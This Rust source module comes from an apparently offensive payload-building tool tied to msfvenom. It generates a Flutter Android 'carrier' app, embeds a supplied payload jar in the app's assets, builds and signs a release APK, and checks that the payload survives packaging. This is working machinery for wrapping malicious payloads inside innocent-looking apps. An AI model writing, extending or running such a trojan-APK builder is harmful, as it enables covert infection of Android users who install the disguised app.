use std::ffi::OsString;
use std::io::Write;
use std::ops::Deref;
use std::path::{Path, PathBuf};

use tempfile::{Builder, TempPath};

use crate::apk;
use crate::config::RunContext;
use crate::error::FatratError;
use crate::exec;
use crate::msfvenom::Artifact;
use crate::tools::{self, Tool};
use crate::verify::{self, ArtifactKind};

pub use crate::apk::{CarrierSpec, KeystoreRef};

mod checks;
pub use checks::{doctor, CarrierDoctor, PinCheck};

pub const FLUTTER_VERSION: &str = "3.50.1";
pub const GRADLE_VERSION: &str = "9.5.0";
pub const GRADLE_SHA256: &str = "a3c4ba4aca8f0075688b9c5b18939fd28e8cb4357c227da5c1d9f38343791439";
pub const COMPILE_SDK: u32 = 36;
pub const TARGET_SDK: u32 = 36;
pub const MIN_SDK: u32 = 24;
pub const ANDROID_SDK_DIR: &str = "android-sdk";
pub const DEBUG_KEY_ALIAS: &str = "androiddebugkey";
pub const DEBUG_KEY_STORE_PASS: &str = "android";
pub const PAYLOAD_ASSET_DIR: &str = "assets/payload";
pub const APK_NAME: &str = "app-arm64-v8a-release.apk";
pub const DEPS: &[&str] = &[
    "flutter",
    "java",
    "keytool",
    "apksigner",
    "aapt2",
    "zipalign",
];
const SDK_PINS: &[(&str, &str)] = &[
    ("cmdline-tools", "cmdline-tools/23.0"),
    ("build-tools", "build-tools/37.0.0"),
    ("platform-tools", "platform-tools"),
    ("platforms;android-36", "platforms/android-36"),
];

macro_rules! template {
    ($($rel:literal => $file:literal),* $(,)?) => {
        &[$(($rel, include_str!($file))),*]
    };
}

const TEMPLATE: &[(&str, &str)] = template! {
    "pubspec.yaml" => "../templates/flutter_carrier/pubspec.yaml",
    "analysis_options.yaml" => "../templates/flutter_carrier/analysis_options.yaml",
    "lib/main.dart" => "../templates/flutter_carrier/lib/main.dart",
    "android/settings.gradle.kts" => "../templates/flutter_carrier/android/settings.gradle.kts",
    "android/build.gradle.kts" => "../templates/flutter_carrier/android/build.gradle.kts",
    "android/gradle.properties" => "../templates/flutter_carrier/android/gradle.properties",
    "android/gradle/wrapper/gradle-wrapper.properties" => "../templates/flutter_carrier/android/gradle/wrapper/gradle-wrapper.properties",
    "android/app/build.gradle.kts" => "../templates/flutter_carrier/android/app/build.gradle.kts",
    "android/app/src/main/AndroidManifest.xml" => "../templates/flutter_carrier/android/app/src/main/AndroidManifest.xml",
    "android/app/src/main/res/values/styles.xml" => "../templates/flutter_carrier/android/app/src/main/res/values/styles.xml",
    "android/app/src/main/res/drawable/launch_background.xml" => "../templates/flutter_carrier/android/app/src/main/res/drawable/launch_background.xml",
    "android/app/src/main/kotlin/{{ kotlin_path }}/MainActivity.kt" => "../templates/flutter_carrier/android/app/src/main/kotlin/carrier/MainActivity.kt",
};

const DEBUG_SIGNING: &str = "signingConfig = signingConfigs.getByName(\"debug\")";
const RELEASE_SIGNING: &str = "signingConfig = signingConfigs.getByName(\"release\")";

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Abi {
    Arm64V8a,
}

impl Abi {
    pub fn as_str(self) -> &'static str {
        "arm64-v8a"
    }
}

pub fn sdk_root(ctx: &RunContext) -> PathBuf {
    std::env::var_os("ANDROID_SDK_ROOT")
        .map(PathBuf::from)
        .unwrap_or_else(|| ctx.thetustrat_home.join(ANDROID_SDK_DIR))
}

#[derive(Debug)]
pub struct GeneratedProject {
    path: PathBuf,
    _key_properties: TempPath,
}

impl Deref for GeneratedProject {
    type Target = Path;

    fn deref(&self) -> &Path {
        &self.path
    }
}

pub fn generate_project(
    ctx: &RunContext,
    spec: &CarrierSpec,
    payload_jar: &Path,
    out_dir: &Path,
) -> Result<GeneratedProject, FatratError> {
    spec.validate()?;
    let project = out_dir.join(&spec.project_name);
    let kotlin_path = spec.kotlin_path();
    let vars = [
        ("project_name", spec.project_name.as_str()),
        ("org", spec.org.as_str()),
        ("package", spec.package.as_str()),
        ("abi", spec.abi.as_str()),
        ("kotlin_path", kotlin_path.as_str()),
    ];
    for (rel, body) in TEMPLATE {
        let target = project.join(render(rel, &vars));
        if let Some(parent) = target.parent() {
            std::fs::create_dir_all(parent)?;
        }
        std::fs::write(&target, render(body, &vars))?;
    }
    patch_signing(&project)?;
    write_local_properties(&project, ctx)?;
    embed_payload(&project, payload_jar)?;
    let properties = write_key_properties(&project, &spec.keystore)?;
    Ok(GeneratedProject {
        path: project,
        _key_properties: properties,
    })
}

pub async fn build_apk(ctx: &RunContext, project_dir: &Path) -> Result<PathBuf, FatratError> {
    let tool = tools::find("flutter")?;
    let bin = tool.resolve(ctx)?;
    let args: Vec<OsString> = ["build", "apk", "--release", "--split-per-abi"]
        .iter()
        .map(OsString::from)
        .collect();
    run_wrapped(ctx, tool, &bin, &[], Some(project_dir), &args).await?;
    let apk = project_dir
        .join("build/app/outputs/flutter-apk")
        .join(APK_NAME);
    if !apk.is_file() {
        return Err(FatratError::VerificationFailed {
            artifact: apk.display().to_string(),
            expected: "flutter release APK".into(),
            found: "missing".into(),
        });
    }
    Ok(apk)
}

pub async fn sign_and_verify(
    ctx: &RunContext,
    apk: &Path,
    keystore: &KeystoreRef,
    payload: &Path,
    package: &str,
) -> Result<Artifact, FatratError> {
    keystore.validate()?;
    let (signed, argv) = apk::sign_apk(ctx, apk, keystore).await?;
    let verified = verify::verify_or_retain(ctx, &signed, ArtifactKind::Zip)?;
    apk::check_signature(ctx, &signed, keystore).await?;
    apk::check_alignment(ctx, &signed).await?;
    apk::check_badging(ctx, &signed, package).await?;
    apk::check_payload(&signed, payload)?;
    let name = apk
        .file_name()
        .map(|n| format!("{}-signed.apk", n.to_string_lossy()))
        .unwrap_or_else(|| "carrier-signed.apk".into());
    let published = ctx.out_dir.join(name);
    publish(&signed, &published)?;
    Ok(Artifact {
        path: published,
        kind: ArtifactKind::Zip,
        argv,
        bytes: Some(verified.bytes),
        sha256: Some(verified.sha256),
    })
}

fn patch_signing(project: &Path) -> Result<(), FatratError> {
    let path = project.join("android/app/build.gradle.kts");
    let text = std::fs::read_to_string(&path)?;
    if text.contains(RELEASE_SIGNING) {
        return Ok(());
    }
    if !text.contains(DEBUG_SIGNING) {
        return Err(FatratError::Tool(format!(
            "{}: no signingConfig line to patch",
            path.display()
        )));
    }
    std::fs::write(&path, text.replace(DEBUG_SIGNING, RELEASE_SIGNING))?;
    Ok(())
}

fn write_key_properties(project: &Path, keystore: &KeystoreRef) -> Result<TempPath, FatratError> {
    let body = format!(
        "storeFile={}\nstorePassword={}\nkeyAlias={}\nkeyPassword={}\n",
        properties_escape(&keystore.path.display().to_string()),
        properties_escape(&keystore.store_pass),
        keystore.alias,
        properties_escape(&keystore.key_pass),
    );
    let mut file = Builder::new()
        .prefix("key.properties")
        .rand_bytes(0)
        .tempfile_in(project.join("android"))?;
    file.write_all(body.as_bytes())?;
    Ok(file.into_temp_path())
}

fn write_local_properties(project: &Path, ctx: &RunContext) -> Result<(), FatratError> {
    let body = format!(
        "sdk.dir={}\nflutter.sdk={}\n",
        properties_escape(&sdk_root(ctx).display().to_string()),
        properties_escape(&flutter_sdk_root(ctx)?.display().to_string()),
    );
    std::fs::write(project.join("android/local.properties"), body)?;
    Ok(())
}

fn embed_payload(project: &Path, payload: &Path) -> Result<(), FatratError> {
    let name = payload
        .file_name()
        .and_then(|n| n.to_str())
        .ok_or_else(|| FatratError::Tool("payload jar has no file name".into()))?;
    let dir = project.join("android/app/src/main").join(PAYLOAD_ASSET_DIR);
    std::fs::create_dir_all(&dir)?;
    std::fs::copy(payload, dir.join(name))?;
    Ok(())
}

/// Runs a pinned tool with extra env (keystore passwords, JAVA_HOME) in memory —
/// never writes secrets into a shell wrapper on disk.
pub(crate) async fn run_wrapped(
    ctx: &RunContext,
    tool: &Tool,
    _program: &Path,
    secrets: &[(&str, &str)],
    cwd: Option<&Path>,
    args: &[OsString],
) -> Result<exec::ExecOutput, FatratError> {
    let mut extra_env: Vec<(OsString, OsString)> = secrets
        .iter()
        .map(|(k, v)| (OsString::from(*k), OsString::from(*v)))
        .collect();
    if let Some(jdk) = jdk_home(ctx) {
        extra_env.push(("JAVA_HOME".into(), jdk.as_os_str().to_owned()));
        let mut path_entries = vec![jdk.join("bin")];
        if let Ok(bin) = tool.resolve(ctx) {
            path_entries.push(bin.parent().unwrap_or(Path::new("/")).to_path_buf());
        }
        path_entries.push(ctx.thetustrat_home.join("bin"));
        for system in ["/usr/bin", "/bin", "/usr/sbin", "/sbin"] {
            let candidate = PathBuf::from(system);
            if candidate.is_dir() {
                path_entries.push(candidate);
            }
        }
        let path = std::env::join_paths(&path_entries)
            .map_err(|e| FatratError::Tool(format!("PATH: {e}")))?;
        extra_env.push(("PATH".into(), path));
    }
    let mut output = exec::run_with_opts(
        ctx,
        tool,
        args,
        ctx.timeout_for(&tool.name),
        exec::RunOpts { cwd, extra_env },
    )
    .await?;
    if !output.success && (!secrets.is_empty() || cwd.is_some()) {
        // A signing tool or Gradle can echo env or key.properties on failure.
        output.stderr.clear();
    }
    output.checked()
}

fn jdk_home(ctx: &RunContext) -> Option<PathBuf> {
    if let Ok(tool) = tools::find("java") {
        if let Ok(bin) = tool.resolve(ctx) {
            if let Some(home) = bin.parent().and_then(Path::parent) {
                if home.join("bin/java").exists() {
                    return Some(home.to_path_buf());
                }
            }
        }
    }
    let pinned = ctx.thetustrat_home.join("jdk/17");
    if pinned.join("bin/java").exists() {
        return Some(pinned);
    }
    None
}

fn flutter_sdk_root(ctx: &RunContext) -> Result<PathBuf, FatratError> {
    let bin = tools::find("flutter")?.resolve(ctx)?;
    Ok(bin
        .parent()
        .and_then(Path::parent)
        .unwrap_or(&bin)
        .to_path_buf())
}

fn render(template: &str, vars: &[(&str, &str)]) -> String {
    let mut out = template.to_owned();
    for (key, value) in vars {
        out = out.replace(&format!("{{{{ {key} }}}}"), value);
    }
    out
}

fn publish(staged: &Path, final_path: &Path) -> Result<(), FatratError> {
    crate::publish::publish(staged, final_path)
}

fn properties_escape(value: &str) -> String {
    let mut out = String::with_capacity(value.len());
    for c in value.chars() {
        match c {
            '\\' => out.push_str("\\\\"),
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            '=' | ':' | '#' | '!' => {
                out.push('\\');
                out.push(c);
            }
            _ => out.push(c),
        }
    }
    out
}
